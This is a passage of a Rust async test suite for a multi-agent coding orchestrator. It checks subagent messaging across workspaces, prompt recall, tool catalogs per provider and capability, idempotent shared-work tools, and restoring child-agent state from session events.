        .unwrap()
        .snapshot
        .status = SubagentStatus::Stopped;
    team.table
        .lock()
        .await
        .entries
        .get_mut(&child)
        .unwrap()
        .snapshot
        .lifecycle = Some(SubagentLifecycle::Stopped);
    team.deliver_child_message(child, wake.message_id)
        .await
        .unwrap();
    assert!(team.table.lock().await.entries[&child].commands.is_none());
    assert_eq!(
        team.table.lock().await.entries[&child].snapshot.status,
        SubagentStatus::Stopped
    );
    scratch.discard().await;
}

#[tokio::test]
async fn explicitly_addressed_sessions_get_an_authorized_cross_workspace_channel() {
    #[cfg(unix)]
    let directory = tempfile::Builder::new()
        .prefix("borg-dm-")
        .tempdir_in("/tmp")
        .unwrap();
    #[cfg(not(unix))]
    let directory = tempdir().unwrap();
    let sender = Uuid::new_v4();
    let recipient = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(sender).await.unwrap();
    store.create_session(recipient).await.unwrap();
    let workspace = store.workspace_store().await.unwrap().unwrap();
    let human = crate::local_human_participant_id("Human");
    workspace
        .ensure_execution_workspace(sender, "sender", human, "Human", sender, "Sender")
        .await
        .unwrap();
    workspace
        .ensure_execution_workspace(
            recipient,
            "recipient",
            human,
            "Human",
            recipient,
            "Recipient",
        )
        .await
        .unwrap();
    let host_id = Uuid::new_v4();
    for session in [sender, recipient] {
        let mut binding = store.workspace_binding(session).await.unwrap().unwrap();
        binding.host_id = Some(host_id);
        store.attach_workspace(binding).await.unwrap();
    }
    let sender_coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        sender,
        launch(),
        1,
        Arc::new(crate::LocalAgentTurnExecutor::default()),
        store.clone(),
    )
    .unwrap();
    let recipient_coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        recipient,
        launch(),
        1,
        Arc::new(crate::LocalAgentTurnExecutor::default()),
        store,
    )
    .unwrap();

    #[cfg(unix)]
    let (_control_servers, mut received) = {
        let mut servers = Vec::new();
        let mut receivers = Vec::new();
        for session_id in [sender, recipient] {
            let writer = crate::SessionWriterLease::try_acquire(
                directory.path().join(format!("{session_id}.lock")),
            )
            .unwrap()
            .unwrap();
            let (commands, receiver) = mpsc::channel(1);
            let server = crate::LocalSessionControlServer::start(
                crate::session_control_socket_path(directory.path(), session_id),
                session_id,
                &writer,
                commands,
            )
            .unwrap();
            servers.push((server, writer));
            receivers.push(receiver);
        }
        (servers, receivers)
    };

    sender_coordinator
        .store
        .append(SessionEvent::new(
            recipient,
            0,
            SessionEventKind::SessionTitled {
                title: "Recipient exploration".into(),
                generated: false,
                usage_tokens: None,
                model: None,
            },
        ))
        .await
        .unwrap();
    let instances = sender_coordinator
        .call_tool_as(sender, "list_instances", json!({}))
        .await
        .unwrap();
    assert!(
        instances["instances"]
            .as_array()
            .unwrap()
            .iter()
            .any(|entry| {
                entry["id"] == recipient.to_string()
                    && entry["workspace_id"] == recipient.to_string()
                    && entry["local"] == true
            })
    );

    let peer = instances["instances"]
        .as_array()
        .unwrap()
        .iter()
        .find(|entry| entry["id"] == recipient.to_string())
        .unwrap();
    assert_eq!(peer["title"], "Recipient exploration");
    #[cfg(unix)]
    {
        assert_eq!(peer["live"], true);
        assert_eq!(peer["attached_viewers"], 0);
        assert_eq!(peer["attachment"], "detached");
    }
    #[cfg(unix)]
    {
        use tokio::io::AsyncReadExt;
        let mut presence = tokio::net::UnixStream::connect(
            crate::session_control_presence_socket_path(directory.path(), sender),
        )
        .await
        .unwrap();
        let mut acknowledgement = [0_u8; 1];
        presence.read_exact(&mut acknowledgement).await.unwrap();
        let page = sender_coordinator
            .call_tool_as(sender, "list_instances", json!({"limit": 1}))
            .await
            .unwrap();
        assert_eq!(page["instances"][0]["id"], sender.to_string());
        assert_eq!(page["instances"][0]["attachment"], "attached");
        assert_eq!(page["truncated"], true);
    }
    let result = sender_coordinator
        .call_tool_as(
            sender,
            "send_message",
            json!({
                "target": format!("participant:{recipient}"),
                "message": "cross-workspace handoff"
            }),
        )
        .await
        .unwrap();
    assert_eq!(result["queued"], true);
    assert_eq!(result["recipient_count"], 1);
    assert_eq!(result["dispatched_locally"], cfg!(unix));
    assert_eq!(result["relay_pending"], false);
    let message_id: Uuid = serde_json::from_value(result["message_id"].clone()).unwrap();
    #[cfg(unix)]
    assert!(matches!(
        received[1].try_recv().unwrap(),
        HostCommand::TeamPrompt {
            session_id,
            message_id: delivered_id,
            delivery: PromptDelivery::Steer,
            wake: false,
            ..
        } if session_id == recipient && delivered_id == message_id
    ));
    let unread = recipient_coordinator
        .unread_messages_for_session(recipient)
        .await
        .unwrap();
    assert_eq!(unread.len(), 1);
    assert_eq!(unread[0].message_id, message_id);
    recipient_coordinator
        .acknowledge_message_for_session(recipient, message_id)
        .await
        .unwrap();
    assert!(
        recipient_coordinator
            .unread_messages_for_session(recipient)
            .await
            .unwrap()
            .is_empty()
    );

    let reply = recipient_coordinator
        .call_tool_as(
            recipient,
            "followup_task",
            json!({
                "target": format!("participant:{sender}"),
                "message": "handoff received"
            }),
        )
        .await
        .unwrap();
    assert_eq!(reply["workspace_id"], result["workspace_id"]);
    assert_eq!(reply["dispatched_locally"], cfg!(unix));
    #[cfg(unix)]
    assert!(matches!(
        received[0].try_recv().unwrap(),
        HostCommand::TeamPrompt {
            session_id,
            message_id: delivered_id,
            delivery: PromptDelivery::Steer,
            wake: true,
            ..
        } if session_id == sender && reply["message_id"] == delivered_id.to_string()
    ));
    let replies = sender_coordinator
        .unread_messages_for_session(sender)
        .await
        .unwrap();
    assert_eq!(replies.len(), 1);
    assert_eq!(replies[0].delivery, PromptDelivery::Steer);
    assert!(
        !workspace
            .workspace_roster(sender, sender)
            .await
            .unwrap()
            .iter()
            .any(|entry| entry.participant.id == recipient)
    );
    assert!(
        !workspace
            .workspace_roster(recipient, recipient)
            .await
            .unwrap()
            .iter()
            .any(|entry| entry.participant.id == sender)
    );

    let unknown = Uuid::new_v4();
    assert!(
        sender_coordinator
            .call_tool_as(
                sender,
                "send_message",
                json!({"target": format!("session:{unknown}"), "message": "not authorized"}),
            )
            .await
            .unwrap_err()
            .to_string()
            .contains("unknown message target")
    );

    // A discovered remote instance has no local binding; session-style and
    // attributed-label targets must fall back to participant routing.
    let remote = Uuid::new_v4();
    workspace
        .upsert_instance(
            crate::workspace::Participant {
                id: remote,
                display_name: "remote-agent".to_string(),
                kind: crate::workspace::ParticipantKind::Agent,
                created_at: chrono::Utc::now(),
            },
            Some(Uuid::new_v4()),
            None,
        )
        .await
        .unwrap();
    for target in [
        format!("session:{remote}"),
        format!("remote-agent ({remote})"),
    ] {
        let routed = sender_coordinator
            .call_tool_as(
                sender,
                "send_message",
                json!({"target": target, "message": "handoff to remote"}),
            )
            .await
            .unwrap();
        assert_eq!(routed["delivery_state"], "relay_pending");
        assert_eq!(routed["recipient_ids"][0], remote.to_string());
        assert_eq!(routed["sender"], format!("participant:{sender}"));
        let status = sender_coordinator
            .call_tool_as(
                sender,
                "get_message_status",
                json!({"message_id": routed["message_id"]}),
            )
            .await
            .unwrap();
        assert_eq!(status["deliveries"][0]["recipient_id"], remote.to_string());
        assert_eq!(status["deliveries"][0]["state"], "pending");
        assert_eq!(status["deliveries"][0]["attempts"], 0);
    }
    let listed = sender_coordinator
        .call_tool_as(
            sender,
            "list_instances",
            json!({"query": "REMOTE-", "limit": 1}),
        )
        .await
        .unwrap();
    assert_eq!(listed["participant_id"], sender.to_string());
    assert_eq!(listed["total"], 1);
    assert_eq!(listed["truncated"], false);
    assert_eq!(listed["instances"][0]["id"], remote.to_string());
    assert_eq!(listed["instances"][0]["local"], false);
    assert_eq!(listed["instances"][0]["live"], false);
    assert_eq!(listed["instances"][0]["stale"], false);
    assert!(listed["instances"][0]["seen_at"].is_string());
    let listed = sender_coordinator
        .call_tool_as(sender, "list_instances", json!({"host_id": host_id}))
        .await
        .unwrap();
    let local_entry = listed["instances"]
        .as_array()
        .unwrap()
        .iter()
        .find(|entry| entry["id"] == recipient.to_string())
        .expect("local recipient is listed by host");
    assert_eq!(local_entry["local"], true);
    assert_eq!(local_entry["live"], cfg!(unix));
    assert_eq!(local_entry["workspace_name"], "recipient");
    scratch.discard().await;
}

#[tokio::test]
async fn focused_human_prompt_and_recall_target_the_exact_child_actor() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        launch(),
        3,
        Arc::new(crate::LocalAgentTurnExecutor::default()),
        store,
    )
    .unwrap();
    let mut table = coordinator.table.lock().await;
    let child = table.reserve("worker", &launch()).unwrap();
    let child_session_id = child.session_id;
    let (commands, mut received) = mpsc::channel(2);
    let entry = table.entries.get_mut(&child.session_id).unwrap();
    entry.snapshot.status = SubagentStatus::Running;
    entry.snapshot.lifecycle = Some(SubagentLifecycle::Running);
    entry.commands = Some(commands);
    drop(table);
    coordinator
        .store
        .register_child_session(root, child_session_id)
        .await
        .unwrap();
    coordinator
        .store
        .append(SessionEvent::new(
            child_session_id,
            0,
            SessionEventKind::SessionStarted,
        ))
        .await
        .unwrap();
    coordinator
        .store
        .append(SessionEvent::new(
            child_session_id,
            0,
            SessionEventKind::SessionConfigured {
                cwd: child.cwd.clone(),
                provider: child.provider,
                model: child.model.clone(),
                effort: child.effort.clone(),
                fast: false,
                ultrafast: false,
                response_language: crate::ResponseLanguage::Auto,
                permission_mode: PermissionMode::Manual,
                speed_support: Default::default(),
            },
        ))
        .await
        .unwrap();

    let message_id = Uuid::new_v4();
    coordinator
        .prompt_child(
            "worker",
            message_id,
            "inspect the scheduler".to_string(),
            vec![PathBuf::from("/workspace/trace.txt")],
            PromptDelivery::Steer,
        )
        .await
        .unwrap();
    assert!(
        coordinator
            .store
            .contains_message(child_session_id, message_id)
            .await
            .unwrap()
    );
    let HostCommand::Prompt {
        session_id,
        message_id: received_id,
        text,
        attachments,
        delivery,
        ..
    } = received.recv().await.unwrap()
    else {
        panic!("expected direct child prompt");
    };
    assert_eq!(session_id, child.session_id);
    assert_eq!(received_id, message_id);
    assert_eq!(text, "inspect the scheduler");
    assert_eq!(attachments, [PathBuf::from("/workspace/trace.txt")]);
    assert_eq!(delivery, PromptDelivery::Steer);

    coordinator
        .recall_child_prompt("worker", Some(message_id))
        .await
        .unwrap();
    let HostCommand::RecallQueuedPrompt {
        session_id,
        message_id: recalled_id,
    } = received.recv().await.unwrap()
    else {
        panic!("expected exact child prompt recall");
    };
    assert_eq!(session_id, child.session_id);
    assert_eq!(recalled_id, Some(message_id));
    scratch.discard().await;
}

#[tokio::test]
async fn broadcast_is_rejected_when_multiplayer_is_disabled() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    let mut disabled = launch();
    disabled.capabilities.multiplayer = false;
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        disabled,
        1,
        Arc::new(crate::LocalAgentTurnExecutor::default()),
        store,
    )
    .unwrap();
    assert!(
        coordinator
            .broadcast_message_as(root, "blocked")
            .await
            .is_err()
    );
    scratch.discard().await;
}

#[test]
fn tool_catalog_exposes_one_complete_lifecycle() {
    let names = subagent_tool_specs(CodingProvider::Codex)
        .into_iter()
        .filter_map(|tool| tool["name"].as_str().map(str::to_string))
        .collect::<Vec<_>>();
    assert_eq!(
        names,
        [
            "scout",
            "spawn_agent",
            "get_agent_goal",
            "control_agent_goal",
            "team_snapshot",
            "inspect_agent",
            "team_batch",
            "get_team_operation",
            "list_agents",
            "configure_agent",
            "list_workspace_participants",
            "list_instances",
            "send_message",
            "followup_task",
            "broadcast_team",
            "list_unread_team_messages",
            "acknowledge_team_message",
            "get_message_status",
            "interrupt_agent",
            "wait_agent"
        ]
    );
}

#[test]
fn shared_work_tools_are_absent_when_the_capability_is_disabled() {
    let names = agent_tool_specs_with_capabilities(CodingProvider::Codex, false, false, None)
        .into_iter()
        .filter_map(|tool| tool["name"].as_str().map(str::to_string))
        .collect::<Vec<_>>();
    assert!(!names.iter().any(|name| is_shared_work_tool(name)));
    assert!(!names.iter().any(|name| name == "spawn_agent"));

    let enabled = agent_tool_specs_with_capabilities(CodingProvider::Codex, false, true, None)
        .into_iter()
        .filter_map(|tool| tool["name"].as_str().map(str::to_string))
        .collect::<Vec<_>>();
    assert!(enabled.iter().any(|name| name == "create_shared_work"));
    assert!(enabled.iter().any(|name| name == "request_work_review"));
}

#[test]
fn every_execution_lane_exposes_the_same_borg_control_plane() {
    let common = [
        "get_tool_context",
        "consult_model",
        "get_goal",
        "get_plan",
        "update_plan",
        "lsp_diagnostics",
        "lsp_workspace_diagnostics",
        "list_plugins",
        "read_plugin",
        "get_agent_settings",
        "update_agent_settings",
        "create_plugin",
        "create_extension",
        "list_workflows",
        "run_workflow",
        "query_history",
        "history_index",
    ];
    for provider in [
        CodingProvider::Codex,
        CodingProvider::Claude,
        CodingProvider::OpenRouter,
        CodingProvider::OpenAiCompatible,
    ] {
        let names = agent_tool_specs_with_capabilities(provider, false, false, None)
            .into_iter()
            .filter_map(|tool| tool["name"].as_str().map(str::to_owned))
            .collect::<Vec<_>>();
        for required in common {
            assert!(
                names.iter().any(|name| name == required),
                "{provider:?} lane is missing Borg tool {required}"
            );
        }
        assert!(
            !names.iter().any(|name| name == "runtime_exec"),
            "{provider:?} lane leaked the internal persistent runtime selector"
        );
    }
}

#[test]
fn update_plan_accepts_legacy_aliases_but_advertises_the_canonical_contract() {
    let args: UpdatePlanArgs = serde_json::from_value(json!({
        "steps": [{"step": "Inspect the release path", "status": "done"}]
    }))
    .unwrap();

    assert_eq!(args.plan.len(), 1);
    assert_eq!(args.plan[0].content, "Inspect the release path");
    assert_eq!(args.plan[0].status, crate::PlanItemStatus::Completed);

    let update_plan = agent_tool_specs(CodingProvider::Codex)
        .into_iter()
        .find(|tool| tool["name"] == "update_plan")
        .expect("update_plan tool spec");
    let schema = &update_plan["inputSchema"];
    assert_eq!(schema["required"], json!(["plan"]));
    assert_eq!(
        schema["properties"]["plan"]["maxItems"],
        crate::session::MAX_PLAN_ITEMS
    );
    assert_eq!(
        schema["properties"]["plan"]["items"]["properties"]["content"]["maxLength"],
        crate::session::MAX_PLAN_ITEM_CONTENT_CHARS
    );
    assert_eq!(
        schema["properties"]["plan"]["items"]["required"],
        json!(["content", "status"])
    );
    let description = update_plan["description"].as_str().unwrap();
    assert!(description.contains("Exact call:"));
    assert!(description.contains("500 characters"));
}

#[test]
fn persistent_peer_tool_is_root_only_and_not_recursive() {
    let root_names = agent_tool_specs_with_capabilities_and_consultation(
        CodingProvider::Codex,
        true,
        false,
        None,
        true,
        true,
        false,
    )
    .into_iter()
    .filter_map(|tool| tool["name"].as_str().map(str::to_owned))
    .collect::<Vec<_>>();
    assert!(root_names.iter().any(|name| name == "consult_peer"));
    assert!(root_names.iter().any(|name| name == "rotate_peer"));

    let child_names = agent_tool_specs_with_capabilities_and_consultation(
        CodingProvider::Claude,
        true,
        false,
        None,
        false,
        false,
        false,
    )
    .into_iter()
    .filter_map(|tool| tool["name"].as_str().map(str::to_owned))
    .collect::<Vec<_>>();
    assert!(!child_names.iter().any(|name| name == "consult_peer"));
    assert!(!child_names.iter().any(|name| name == "consult_model"));
    assert!(!child_names.iter().any(|name| name == "rotate_peer"));
}

#[tokio::test]
async fn shared_work_tools_are_idempotent_atomic_and_replayable() {
    let workspace_id = Uuid::new_v4();
    let human_id = Uuid::new_v4();
    let agent_id = Uuid::new_v4();
    let (scratch, session) = crate::session_store::postgres::testing::session_store().await;
    let store = session
        .workspace_store()
        .await
        .unwrap()
        .expect("session store exposes the canonical workspace projection");
    store
        .ensure_execution_workspace(
            workspace_id,
            "shared tools",
            human_id,
            "Human",
            agent_id,
            "Agent",
        )
        .await
        .unwrap();
    let tools = SharedWorkToolContext::new(store, workspace_id, agent_id);

    let create_args = json!({
        "title": "Verify boundary delivery",
        "detail": "Exercise the real provider boundary.",
        "idempotency_key": "work:boundary-delivery"
    });
    let created = tools
        .call("create_shared_work", create_args.clone())
        .await
        .unwrap();
    let retried = tools.call("create_shared_work", create_args).await.unwrap();
    assert_eq!(created, retried);
    assert!(
        tools
            .call(
                "create_shared_work",
                json!({
                    "title": "Conflicting payload",
                    "idempotency_key": "work:boundary-delivery"
                }),
            )
            .await
            .unwrap_err()
            .to_string()
            .contains("idempotency conflict")
    );

    let work_id: Uuid = serde_json::from_value(created["id"].clone()).unwrap();
    assert_eq!(created["id"], created["work"]["id"]);
    assert_eq!(created["work"], created["kind"]["work"]);
    assert_ne!(created["event_id"], created["id"]);
    let claim_args = json!({
        "work_id": work_id,
        "idempotency_key": "claim:boundary-delivery"
    });
    let claim = tools
        .call("claim_shared_work", claim_args.clone())
        .await
        .unwrap();
    assert_eq!(
        claim,
        tools.call("claim_shared_work", claim_args).await.unwrap()
    );
    tools
        .call(
            "request_work_review",
            json!({
                "work_id": work_id,
                "requested_reviewer_id": human_id,
                "instructions": "Review the boundary trace.",
                "idempotency_key": "review-request:boundary-delivery"
            }),
        )
        .await
        .unwrap();

    let replay = tools
        .call("list_shared_work", json!({ "limit": 20 }))
        .await
        .unwrap();
    let events = replay["events"].as_array().unwrap();
    assert_eq!(events.len(), 3);
    assert_eq!(events[0]["kind"]["type"], "work_created");
    assert_eq!(events[1]["kind"]["type"], "work_claimed");
    assert_eq!(events[2]["kind"]["type"], "review_requested");
    scratch.discard().await;
}

#[test]
fn autonomous_team_defaults_workers_to_low_without_overriding_tool_input() {
    let mut team_launch = launch();
    team_launch.team_policy = Some(crate::TeamPreset::XhighDirectorLowWorkers.policy(
        Uuid::new_v4(),
        Uuid::new_v4(),
        Uuid::new_v4(),
        std::iter::empty(),
        crate::ProviderId("codex".into()),
    ));
    assert_eq!(
        effective_worker_effort(&team_launch, None).as_deref(),
        Some("low")
    );
    assert_eq!(
        effective_worker_effort(&team_launch, Some("high".into())).as_deref(),
        Some("high")
    );
    team_launch.team_policy = None;
    assert_eq!(
        effective_worker_effort(&team_launch, None).as_deref(),
        Some("high")
    );
}

#[test]
fn autonomous_team_policy_is_visible_in_spawn_tool_metadata() {
    let policy = crate::TeamPreset::XhighDirectorLowWorkers.policy(
        Uuid::new_v4(),
        Uuid::new_v4(),
        Uuid::new_v4(),
        std::iter::empty(),
        crate::ProviderId("codex".into()),
    );
    let spawn = agent_tool_specs_with_team_policy(CodingProvider::Codex, true, Some(&policy))
        .into_iter()
        .find(|tool| tool["name"] == "spawn_agent")
        .unwrap();
    assert!(
        spawn["description"]
            .as_str()
            .unwrap()
            .contains("Effective autonomous-team policy")
    );
}

#[test]
fn disabled_catalog_omits_subagent_tools() {
    let names = agent_tool_specs_with_subagents(CodingProvider::Codex, false)
        .into_iter()
        .filter_map(|tool| tool["name"].as_str().map(str::to_string))
        .collect::<Vec<_>>();
    assert!(!names.iter().any(|name| name == "spawn_agent"));
    assert!(!names.iter().any(|name| name == "send_message"));
}

#[test]
fn subagent_tool_and_validation_use_the_provider_model_catalog() {
    let catalog = CodingProvider::Codex
        .model_catalog()
        .expect("Codex catalog");
    let spawn = subagent_tool_specs(CodingProvider::Codex)
        .into_iter()
        .find(|tool| tool["name"] == "spawn_agent")
        .expect("spawn_agent tool");
    let description = spawn["description"].as_str().expect("description");
    for (model, _) in catalog.selectable_models {
        assert!(
            description.contains(model),
            "agent-facing description omitted {model}"
        );
        validate_subagent_overrides(CodingProvider::Codex, Some(model), None)
            .expect("catalog model should be accepted");
    }
    assert!(description.contains("gpt-6-luna"));
    assert!(description.contains("gpt-6.1-sol (Sol 6.1)"));
    assert!(
        validate_subagent_overrides(CodingProvider::Codex, Some("not-a-codex-model"), None)
            .is_err()
    );
}

#[test]
fn every_parent_model_can_see_codex_luna_as_a_subagent_option() {
    for parent in [
        CodingProvider::Codex,
        CodingProvider::Claude,
        CodingProvider::OpenRouter,
    ] {
        let spawn = subagent_tool_specs(parent)
            .into_iter()
            .find(|tool| tool["name"] == "spawn_agent")
            .expect("spawn_agent tool");
        let examples = spawn["inputSchema"]["properties"]["model"]["examples"]
            .as_array()
            .unwrap();
        for catalog in borg_provider::runtime::MODEL_CATALOGS {
            for (model, _) in catalog.selectable_models {
                assert!(
                    examples.contains(&json!(model)),
                    "{parent:?} omitted {model}"
                );
            }
        }
        assert!(
            spawn["description"]
                .as_str()
                .is_some_and(|description| description.contains("gpt-6-luna (Luna)")),
            "parent {parent:?} omitted Luna from its orchestration instructions"
        );
        assert!(
            spawn["inputSchema"]["properties"]["model"]["description"]
                .as_str()
                .is_some_and(|description| description.contains("gpt-6-luna")),
            "parent {parent:?} omitted Luna from the model argument metadata"
        );
    }
}

#[tokio::test]
async fn durable_parent_activity_restores_child_topology() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let child_id = Uuid::new_v4();
    let now = Utc::now();
    let mut snapshot = SubagentSnapshot {
        desktop: false,
        session_id: child_id,
        parent_session_id: root,
        task_name: "/root/review_api".into(),
        status: SubagentStatus::Starting,
        lifecycle: None,
        source: None,
        provider: CodingProvider::Codex,
        model: Some("gpt-test".into()),
        effort: Some("high".into()),
        fast: false,
        ultrafast: false,
        cwd: PathBuf::from("/workspace"),
        created_at: now,
        updated_at: now,
        detail: None,
        final_text: None,
        usage: SubagentUsage::default(),
        interrupted_by: None,
    };
    let started = SessionEvent::new(
        root,
        1,
        SessionEventKind::SubagentActivity {
            activity: SubagentActivityKind::Started,
            agent: snapshot.clone(),
            event: None,
        },
    );
    snapshot.status = SubagentStatus::Stopped;
    snapshot.detail = Some("done".into());
    let stopped = SessionEvent::new(
        root,
        2,
        SessionEventKind::SubagentActivity {
            activity: SubagentActivityKind::Stopped,
            agent: snapshot.clone(),
            event: None,
        },
    );
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        launch(),
        3,
        Arc::new(crate::LocalAgentTurnExecutor::default()),
        store,
    )
    .unwrap();
    let mut nested = snapshot.clone();
    nested.session_id = Uuid::new_v4();
    nested.parent_session_id = child_id;
    nested.task_name = "/root/review_api/helper".into();
    let nested_event = SessionEvent::new(
        root,
        3,
        SessionEventKind::SubagentActivity {
            activity: SubagentActivityKind::Stopped,
            agent: nested.clone(),
            event: None,
        },
    );
    let mut unrelated = nested.clone();
    unrelated.session_id = Uuid::new_v4();
    unrelated.parent_session_id = Uuid::new_v4();
    let unrelated_event = SessionEvent::new(
        root,
        4,
        SessionEventKind::SubagentActivity {
            activity: SubagentActivityKind::Stopped,
            agent: unrelated,
            event: None,
        },
    );
    coordinator
        .restore_from_events(&[started, stopped, nested_event, unrelated_event])
        .await
        .unwrap();

    assert_eq!(
        coordinator
            .resolve_snapshot(child_id.to_string().as_str())
            .await
            .unwrap()
            .status,
        SubagentStatus::Stopped
    );
    assert_eq!(coordinator.list(None).await.len(), 2);
    assert_eq!(
        coordinator
            .resolve_snapshot("/root/review_api/helper")
            .await
            .unwrap()
            .parent_session_id,
        child_id
    );

    let message_id = Uuid::new_v4();
    let partial = SessionEvent::new(
        root,
        3,
        SessionEventKind::SubagentActivity {
            activity: SubagentActivityKind::Updated,
            agent: snapshot.clone(),
            event: Some(Box::new(SessionEvent::new(
                child_id,
                0,
                SessionEventKind::Message {
                    message_id,
                    actor: crate::EventActor::Assistant,
                    text: "I".into(),
                    attachments: Vec::new(),
                    status: MessageStatus::InProgress,
                    delivery: None,
                },
            ))),
        },
    );
    coordinator
        .restore_from_events(std::slice::from_ref(&partial))
        .await
        .unwrap();
    assert!(!coordinator.root_message_is_projected(message_id).await);

    let completed = SessionEvent::new(
        root,
        4,
        SessionEventKind::SubagentActivity {
            activity: SubagentActivityKind::Completed,
            agent: snapshot,
            event: Some(Box::new(SessionEvent::new(
                child_id,
                8,
                SessionEventKind::Message {
                    message_id,
                    actor: crate::EventActor::Assistant,
                    text: "I am complete".into(),
                    attachments: Vec::new(),
                    status: MessageStatus::Complete,
                    delivery: None,
                },
            ))),
        },
    );
    coordinator
        .restore_from_events(&[partial, completed])
        .await
        .unwrap();
    assert!(coordinator.root_message_is_projected(message_id).await);

    let receipt = SessionEvent::new(
        root,
        5,
        SessionEventKind::AgentMessageReceived {
            message_id,
            sender_id: Uuid::new_v4(),
            sender_name: "independent reviewer".into(),
            text: "Durable report".into(),
            from_child: None,
            sender_role: None,
        },
    );
    coordinator.restore_from_events(&[receipt]).await.unwrap();
    assert!(coordinator.root_message_is_projected(message_id).await);
    scratch.discard().await;
}

/// Missing membership on an old child must not block or hijack a new task.
#[tokio::test]
async fn a_new_assignment_does_not_take_over_a_child_with_missing_membership() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    let workspace_store = store.workspace_store().await.unwrap().unwrap();
    let human_display_name = std::env::var("USER").unwrap_or_else(|_| "Local user".to_string());
    let human = crate::local_human_participant_id(&human_display_name);
    workspace_store
        .ensure_execution_workspace(root, "workspace", human, &human_display_name, root, "Borg")
        .await
        .unwrap();

    let prompts = Arc::new(StdMutex::new(Vec::new()));
    // Multiplayer stays on: membership is written only under that capability,
    // so a test that turned it off could not lose one.
    let mut root_launch = launch();
    root_launch.cwd = directory.path().to_path_buf();
    let session_store: Arc<dyn SessionStore> = store.clone();
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        root_launch,
        2,
        Arc::new(RecordingPeerExecutor {
            prompts: Arc::clone(&prompts),
        }),
        session_store,
    )
    .unwrap();

    // A worker started and settled the ordinary way. Seeding a roster entry by
    // hand produced something no restore ever produces -- a session with no
    // journal behind it and no actor that could run a turn -- so the candidate
    // has to be a real one.
    let first = coordinator
        .call_tool(
            "spawn_agent",
            json!({
                "action": "delegate task",
                "task_name": "first_task",
                "message": "Complete the first bounded task."
            }),
        )
        .await
        .unwrap();
    let child_session_id = Uuid::parse_str(first["session_id"].as_str().unwrap()).unwrap();
    tokio::time::timeout(Duration::from_secs(10), async {
        loop {
            if coordinator.get(child_session_id).await.unwrap().status == SubagentStatus::Ready {
                break;
            }
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
    })
    .await
    .expect("the first assignment settles before another task is spawned");

    // The state a restart on an older build leaves behind: the binding is
    // re-homed onto the team workspace, and the membership row that move does
    // not carry is gone.
    let binding = store
        .workspace_binding(child_session_id)
        .await
        .unwrap()
        .unwrap();
    assert_eq!(
        binding.workspace_id, root,
        "the child is bound into the team workspace"
    );
    let removed = sqlx::query(
        "delete from workspace_members where workspace_id = $1 and participant_id = $2",
    )
    // These columns are text, and the projection writes them stringified.
    .bind(binding.workspace_id.to_string())
    .bind(binding.participant_id.to_string())
    .execute(store.pool())
    .await
    .unwrap()
    .rows_affected();
    assert_eq!(
        removed, 1,
        "the candidate must start out a member, or this removes nothing and proves nothing"
    );

    let assigned = coordinator
        .assign_task_in_directory_as(
            root,
            SpawnSubagent {
                desktop: false,
                task_name: "materials".to_string(),
                message: "describe the material set".to_string(),
                provider: None,
                model: None,
                effort: None,
                fast: None,
                ultrafast: None,
            },
            None,
        )
        .await
        .expect("a new task must not depend on the old child's membership");
    assert_eq!(
        assigned["reused"],
        serde_json::json!(false),
        "a missing membership must not cause another task to take over this session"
    );

    assert_ne!(assigned["session_id"], first["session_id"]);
    assert_eq!(
        coordinator.get(child_session_id).await.unwrap().task_name,
        "/root/first_task"
    );

    // The new child must execute its own assignment.
    tokio::time::timeout(Duration::from_secs(10), async {
        loop {
            if prompts.lock().expect("peer prompt lock").len() == 2 {
                break;
            }
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
    })
    .await
    .expect("the new worker must execute the task it was assigned");
    let recorded = prompts.lock().expect("peer prompt lock").clone();
    assert!(
        recorded[1].contains("describe the material set"),
        "the executed turn must carry the assigned task: {recorded:?}"
    );

    coordinator.stop_all().await;
    scratch.discard().await;
}

/// A new task must preserve an idle child's name, answer and message address.
#[tokio::test]
async fn a_default_assignment_spawns_and_preserves_an_idle_workers_identity() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    let mut root_launch = launch();
    root_launch.cwd = directory.path().to_path_buf();
    let session_store: Arc<dyn SessionStore> = store.clone();
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        root_launch,
        2,
        Arc::new(RecordingPeerExecutor {
            prompts: Arc::new(StdMutex::new(Vec::new())),
        }),
        session_store,
    )
    .unwrap();
    let first = coordinator
        .call_tool(
            "spawn_agent",
            json!({ "task_name": "rivers", "message": "Fix the rivers, then wait for landing." }),
        )
        .await
        .unwrap();
    let idle = Uuid::parse_str(first["session_id"].as_str().unwrap()).unwrap();
    tokio::time::timeout(Duration::from_secs(10), async {
        while coordinator.get(idle).await.unwrap().status != SubagentStatus::Ready {
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
    })
    .await
    .expect("the first worker settles idle");

    let answer = coordinator.get(idle).await.unwrap().final_text;
    let second = coordinator
        .call_tool(
            "spawn_agent",
            json!({ "task_name": "landing", "message": "Land the branches." }),
        )
        .await
        .unwrap();
    assert_eq!(second["reused"], json!(false));
    assert_ne!(second["session_id"], first["session_id"]);
    let kept = coordinator.get(idle).await.unwrap();
    assert!(
        kept.task_name.ends_with("rivers"),
        "renamed to {}",
        kept.task_name
    );
